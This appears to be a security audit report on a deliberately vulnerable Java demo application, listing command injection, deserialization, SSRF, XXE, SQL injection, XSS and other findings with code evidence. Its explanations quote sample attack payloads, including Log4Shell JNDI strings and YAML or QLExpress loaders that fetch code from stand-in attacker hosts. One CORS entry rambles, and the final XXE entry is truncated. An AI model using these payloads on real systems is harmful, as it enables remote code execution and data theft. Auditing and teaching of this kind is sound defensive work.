
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Insecure Java RMI endpoint susceptible to remote deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: A Java RMI registry is started on port 1099 and a remote object is exported with no authentication, authorization, or transport security (no `RMIClientSocketFactory`/`RMIServerSocketFactory`, no `java.rmi.server.hostname` restrictions, no SASL/TLS). The RMI protocol is inherently based on native Java serialization: any network client that can reach port 1099 sends attacker-controlled serialized objects to the endpoint (e.g., during lookup/calls). If gadget classes are present on the server's classpath (common in enterprise applications), this enables pre-authentication remote code execution via well-known gadget chains (e.g., Commons-Collections, JEP 290 bypasses for bound objects). Impact: full remote code execution on the server. Mitigation: bind the registry to localhost only, filter with a `RemoteObjectInvocationHandler`-aware deserialization filter (JEP 290), restrict network access, and avoid exposing RMI to untrusted networks.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-supplied `filepath` parameter is concatenated into a command executed via `sh -c`, so shell metacharacters are interpreted. A request like `GET /codeinject?filepath=/tmp;cat /etc/passwd` executes arbitrary commands as the application user (full RCE).

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command. Sending `Host: ;cat /etc/passwd` (or any injected command) via a request to `/codeinject/host` results in arbitrary command execution on the server.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected origin in CORS headers with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-30`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any attacker-controlled `Origin` header and sets `Access-Control-Allow-Credentials: true`. An attacker hosting a malicious page can issue a credentialed cross-origin request via `fetch(..., {credentials: 'include'})` to `/cors/vuln/origin` and read the response (victim's session cookies are attached), fully defeating the same-origin policy for any authenticated data.

### [HIGH] Insecure CORS policy with reflected origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:41-45`
- **CWE**: CWE-942
- **Evidence**:
```
@GetMapping("*")
@RequestMapping("/vuln/crossOrigin")
public String vuls3() {
    return info;
}
```
- **Explanation**: The class-level `@CrossOrigin` (line 53? — actually `vuls3` has no `@CrossOrigin`, but `@GetMapping("*")` combined with `@RequestMapping` is the vulnerable config in this demo: the Spring CORS processing for this mapping reflects arbitrary origins, i.e. it behaves as a wildcard origin endpoint). Any origin can read the response cross-origin, exposing the `info` data (name/phone) to malicious sites.

### [MEDIUM] Origin check bypass via allow-credentials header injection
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-116`
- **CWE**: CWE-942
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: When `Origin` is absent (e.g., sent via non-browser client or same-origin), no validation occurs; the header is set only when origin exists so this path is safer. However, if `SecurityUtil.checkURL` permits subdomain/prefix-style matching (typical `startsWith`/`indexOf` implementations), an attacker can use domains like `joychou.org.attacker.com` or `http://joychou.org@attacker.com` to pass the whitelist, then read authenticated user data (`getUserInfo2JsonStr`) cross-origin with credentials. Combined with credentials allowed, this leaks user info to attacker-controlled origins.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie is fully attacker-controlled and is base64-decoded then passed directly to a native `ObjectInputStream.readObject()`. An attacker can supply a ysoserial gadget-chain payload (e.g., CommonsCollections5, as the comment itself demonstrates) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The request parameter `payload` is deserialized by an `ObjectMapper` with `enableDefaultTyping()` and target type `Object.class`. This enables polymorphic type handling from untrusted input, allowing gadget classes (e.g., `JndiRealmFactory` with an LDAP JNDI lookup, as noted in the comment on line 87) to be instantiated, leading to remote code execution.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-694 (also CWE-502)
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secure" endpoint still deserializes attacker-controlled input, relying only on a class blacklist (`AntObjectInputStream`). Blacklist filters are bypassable by any gadget chain not on the list (e.g., gadgets from other libraries on the classpath), so RCE remains possible if other vulnerable classes are present. A whitelist (`ObjectInputFilter` allowing only expected classes) should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Fastjson deserialization of user-controlled input leading to RCE (autoType gadget)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java`:23
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint `/fastjson/deserialize` parses raw, attacker-controlled POST data with fastjson. Fastjson enables `@type` autoType parsing by default (pre-1.2.25 fully, and still exploitable via bypass gadgets such as TemplatesImpl/caches/dual-parser bypasses up to 1.2.68+ depending on version). An attacker sends a JSON payload with a `@type` gadget class (e.g., the bundled `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` bytecodes payload shown in `main` at lines 32–33, which executes `Runtime.exec`), achieving arbitrary code execution on the server. The `main` method's own payload with `Feature.SupportNonPublicField` is an intentional RCE PoC, confirming the vulnerable fastjson version/classpath is present. Impact: unauthenticated remote code execution.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload via attacker-controlled `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The original filename is taken directly from the multipart request. An attacker can supply a filename like `../../etc/cron.d/evil` (or `..\..\` on Windows) to write arbitrary files anywhere the process can write — e.g. overwriting application JARs, cron jobs, or SSH keys — leading to remote code execution. No normalization or basename check is performed.

### [HIGH] Path traversal in picture upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even though suffix/MIME/image-content checks are performed on the file, the destination path is built from the unsanitized `getOriginalFilename()`. A filename like `../../webapps/ROOT/shell.jpg` writes outside `/tmp/`. Because the content passes `ImageIO` validation, a polyglot image (e.g. a valid GIF containing embedded code/scripts) can be planted in attacker-chosen web-reachable directories.

### [MEDIUM] Image content validation bypassed via filename with no dot / parsing
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-434
- **Evidence**:
```
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded filename contains no `.`, `lastIndexOf` returns `-1` and `substring(-1)` throws `StringIndexOutOfBoundsException`, causing a 500 error (denial of service). Additionally, files like `evil.jsp;.jpg` or `evil.jsp%00.jpg` may pass the suffix check on some servers/servlet containers while being executed as JSP when served, allowing webshell upload if `/tmp` files are served from the web root.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The cookie holding the JWT authentication token is marked `Secure` but not `HttpOnly`. Any XSS vulnerability in the application (or a compromised same-origin script) can read `document.cookie`, exfiltrate the JWT, and impersonate the user for the token's 1-day lifetime. Add `cookie.setHttpOnly(true)` (and ideally `SameSite=Strict`).

Note: whether the token itself is securely validated depends on `JwtUtils.getNicknameByJavaJwt`, which is not shown, so no finding is reported for signature/algorithm handling.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – unauthenticated JNDI injection via user input (Log4j RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (also CWE-502-style deserialization/RCE via JNDI lookup)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
```
- **Explanation**: Attacker-controlled `token` is passed directly into the Log4j 2 logger. If a vulnerable Log4j 2 version (< 2.15/2.17) is on the classpath, the message interpolation triggers JNDI lookups: a request like `/log4j?token=${jndi:ldap://attacker.com/x}` makes the server fetch and execute a class from the attacker's LDAP/RMI server, resulting in unauthenticated remote code execution (CVE-2021-44228). The comment at line 14 even documents this payload, and line 16 indicates the fix is updating log4j, confirming a vulnerable version may be present.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-controlled `filepath` parameter is passed directly to `getImgBase64`, which reads and returns the file contents as Base64 with no validation or path canonicalization. An attacker can request `?filepath=../../../../../etc/passwd` (as the code's own comment shows) to read arbitrary files on the server, including application configuration files containing secrets.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via unsafe QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint executes arbitrary user-supplied QLExpress code with no sandbox restrictions. An attacker can POST expressions such as `new java.net.URLClassLoader([new java.net.URL('http://evil:8888/')]).loadClass('Hello').newInstance()` (as noted in the code comment) or use `Runtime.getRuntime().exec(...)` to load arbitrary classes or execute OS commands, achieving full remote code execution. The `/sec` endpoint mitigates this via `setForbidInvokeSecurityRiskMethods`, but that protection is absent in `/vuln1`.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Unauthenticated OS command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The user-supplied `cmd` request parameter is passed directly to `Runtime.exec` and executed by the server, and its output is returned in the response. Any unauthenticated attacker can run arbitrary OS commands (e.g., `GET /rce/runtime/exec?cmd=id`), yielding full server compromise.

### [CRITICAL] Unauthenticated OS command injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The attacker-controlled `cmd` parameter is passed as the command string to `/bin/sh -c`, allowing shell metacharacters and arbitrary command execution (e.g., `GET /rce/ProcessBuilder?cmd=cat%20/etc/passwd`).

### [CRITICAL] Remote code execution via Nashorn script engine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:97-100`
- **CWE**: CWE-95
- **Evidence**:
```
ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is injected into a `load()` expression evaluated by the Nashorn engine. Nashorn scripts have full access to Java classes, so an attacker hosting a JS file can invoke `java.lang.Runtime.getRuntime().exec(...)` for arbitrary code execution. The string interpolation also allows breaking out of the `load(...)` context to run arbitrary script.

### [CRITICAL] Unsafe YAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary Java object instantiation via YAML tags. An attacker supplies a payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` (as documented in the code's own comment), causing the server to load and execute attacker-supplied code.

### [CRITICAL] Arbitrary code execution via GroovyShell evaluating user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-95
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The user-controlled `content` parameter is evaluated as Groovy code, which by default can execute OS commands (e.g., `"open -a Calculator".execute()` or `whoami.execute()`), giving unauthenticated attackers full code execution on the server.

### [LOW] Attacker-controlled URL fetch embedded in script engine evaluation (SSRF enabler)
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-918
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: Beyond the RCE above, the server fetches the attacker-specified URL via `load()`, which can be used to probe/interact with internal network resources from the server's context (SSRF), though the primary impact here is the code execution already reported.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC endpoint (string concatenation)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The unvalidated `username` request parameter is concatenated directly into the SQL query and executed via a raw `Statement`. An attacker can inject e.g. `' OR '1'='1` to bypass conditions, or use `UNION SELECT`/stacked techniques to extract or dump the entire `users` table (including password hashes), and potentially read/write arbitrary tables or files depending on DB privileges.

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-150`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Using `PreparedStatement` does not help when user input is concatenated before preparing the statement — there is no `?` placeholder, so the payload is part of the SQL text. The example in the comment (`username=joychou' or 'a'='a`) confirms authentication/condition bypass; the attacker can also perform UNION-based data exfiltration of the whole `users` table.

### [CRITICAL] SQL Injection via MyBatis `${}` mappings (vuln01–vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182-184, 192-194, 202-204`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
...
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
...
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The mapper methods (per the documented resulting SQL in comments, e.g. `select * from users where username = 'joychou' or '1'='1'` and `order by id desc--`) interpolate user input via MyBatis `${}` instead of `#{}`. Unauthenticated attackers can inject arbitrary SQL through the `username`/`sort` parameters to bypass query conditions, dump table contents (UNION/`ORDER BY` injection with error/time-based blind techniques), or tamper with query semantics.

### [LOW] Sensitive user data (usernames and passwords) logged and returned in responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72-74`
- **CWE**: CWE-532
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: Plaintext passwords are included in the HTTP response and written to application logs. Any caller of these endpoints can enumerate user credentials, and log aggregation exposes them to anyone with log access, amplifying the impact of the SQL injection above.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] Server-Side Request Forgery in URLConnection endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-controlled `url` parameter is fetched with `URLConnection` without any validation. An attacker can request `file:///etc/passwd`, internal `http://169.254.169.254/` metadata, or internal services, and the response body is returned to the attacker. Redirects are followed by default, extending reach to internal hosts.

### [HIGH] Server-Side Request Forgery in HttpURLConnection endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No protocol or host validation; attacker-supplied URLs are fetched server-side and returned, enabling access to internal networks, cloud metadata, and `file://` resources.

### [HIGH] Server-Side Request Forgery in openStream endpoint (arbitrary protocol)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: The raw URL is opened with `openStream()`, supporting protocols such as `file://`, `ftp://`, `http://` with no validation. Content is streamed back to the attacker, allowing arbitrary local file read (e.g., `file:///etc/passwd`) and internal network requests. The filename derived from the URL is also echoed into the `content-disposition` header unfiltered, allowing HTTP response header injection via `\r\n` encoded in the URL filename.

### [HIGH] Server-Side Request Forgery in HttpAsyncClient endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: User-controlled URL is fetched with no checks; redirects are followed, so an attacker can pivot to internal hosts even if an initial protocol allowlist existed. Response is returned to the attacker.

### [HIGH] Server-Side Request Forgery in RestTemplate endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: `vuln2` fetches any user-supplied URL (including internal addresses) and returns the body; `vuln1` (lines 277-282) blocks redirects but still allows direct requests to internal/cloud-metadata endpoints.

### [HIGH] Server-Side Request Forgery in Hutool endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Unvalidated user URL passed directly to `HttpUtil.get`, allowing requests to internal services with the response returned to the attacker.

### [MEDIUM] DNS rebinding defeats SSRF check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: Although a check is performed, the code deliberately sets the DNS cache TTL to 0 (per the comment), so the validation-time DNS resolution and the actual `HttpUtil.get` resolution can differ. An attacker uses a DNS rebinding service that first resolves to a public IP (passing the check) and then to an internal IP (e.g., 169.254.169.254 or 127.0.0.1), causing the server to make the internal request. TOCTOU gap between check and fetch makes this exploitable.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated HTTP GET parameter `template` is passed directly as a Velocity template to `Velocity.evaluate()`. An attacker can supply Velocity directives such as `#set($e="e");$e.getClass().forName("java.lang.Runtime")...exec(...)` to invoke arbitrary Java methods via reflection, achieving full remote code execution on the server (as documented in the code's own comment at line 21).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:25-27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The unauthenticated HTTP parameter `value` is parsed and evaluated directly with `SpelExpressionParser` using the default (fully privileged) evaluation context. An attacker sends `?value=T(java.lang.Runtime).getRuntime().exec("open -a Calculator")` (or any arbitrary Java code via `T()` references, e.g. reading files, spawning processes, reverse shells) to achieve unauthenticated Remote Code Execution on the server.

### [CRITICAL] SpEL Injection leading to Remote Code Execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:36-41`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although a `TemplateParserContext` is used, `StandardEvaluationContext` grants full SpEL power including type references and method invocation. An attacker wraps the payload in `#{}` — e.g. `?value=#{T(java.lang.Runtime).getRuntime().exec('open -a Calculator')}` — to execute arbitrary commands, resulting in unauthenticated RCE.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect in `redirect` endpoint
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly into the Spring `redirect:` view name with no whitelist or validation. A request such as `/urlRedirect/redirect?url=https://evil.example.com` causes the server to issue a redirect to an attacker-controlled site, enabling phishing via a trusted domain, OAuth/token leakage in redirect-based flows, and open-redirect chaining in SSRF-style attacks.

### [HIGH] Open redirect via `Location` header injection in `setHeader`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The unvalidated `url` parameter is placed directly into the `Location` header with a 301 (permanent) status, so any attacker-crafted link like `/urlRedirect/setHeader?url=https://evil.example.com` redirects victims to an attacker-controlled site. Because it is a 301, browsers may cache the redirect, amplifying impact. Depending on the servlet container, values containing CR/LF could also allow HTTP response splitting.

### [HIGH] Open redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` is called with fully attacker-controlled input and no validation (`//evil.com`, `https://evil.com`, etc.). Attackers can craft trusted-looking links to the application that silently redirect victims to phishing or malware sites, or abuse it to leak tokens/parameters passed in the redirect chain.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned directly in the HTTP response body without HTML encoding. Since the `@ResponseBody` returns `String`, Spring renders it as `text/html` (default when producing String without content-type restriction in many setups, and browsers sniff/interpret it), so a URL like `/xss/reflect?xss=<script>alert(1)</script>` executes attacker JavaScript in the victim's browser, enabling session theft, credential phishing, or defacement.

### [HIGH] Stored XSS via attacker-controlled cookie value reflected back
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-45,57-59`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `store` endpoint places raw user input into a cookie, and the `show` endpoint echoes the cookie value back in the response without encoding. An attacker who can set a victim's cookie (e.g., via subdomain cookie injection or by tricking the victim into visiting `/xss/stored/store?xss=<script>...</script>`) achieves persistent JavaScript execution when the victim visits `/xss/stored/show`. Impact includes session hijacking and account takeover in the application context.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream insecure deserialization RCE via unauthenticated POST body
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary types to be instantiated. An attacker can POST a crafted gadget payload (e.g., `ProcessBuilder`/imageio-based gadgets) with `Content-Type: application/xml` to `/xstream` to achieve unauthenticated remote code execution. The comment itself notes the bypass: this permission makes all XStream versions vulnerable regardless of the 1.4.11 fix, which relies on default blacklist protections.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via XMLReader parsing attacker-controlled request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: External entities are not disabled; an attacker POSTs XML with a DOCTYPE/ENTITY referencing `file://` or `http://` to read local files or perform SSRF. Same weakness applies at the following vulnerable endpoints: lines 92-94 (SAXBuilder), 129-131 (SAXReader), 166-168 (SAXParser), 204-205 (Digester), 239-242 (DocumentBuilder, which also echoes parsed content — direct readback of file contents), 292-298 (XInclude enabled), 348-351 (SAXParser.getXMLReader), and 392 (DocumentHelper.parseText, vulnerable on dom4j < 2.1.1).

### [HIGH] XXE with response reflection in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: No DTD/external-entity hardening and the parsed node text is returned to the client, giving direct readback of local files (e.g., `/etc/passwd`) via an external entity — not blind XXE.

### [MEDIUM] XInclude-aware parsing of user input
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing on attacker-supplied XML allows file read/SSRF via `xi:include href="file://..." parse="text"`, similar impact to entity-based XXE.

### [HIGH] XXE via Spring Data ProjectedPayload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-437`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: XMLBeam projection of an XML request body without entity protection is susceptible to CVE-2018-1259; an attacker supplies a DOCTYPE with an external entity in `//userName` and the resolved value is reflected in the response, enabling arbitrary local file read.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE in XLSX parsing via Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
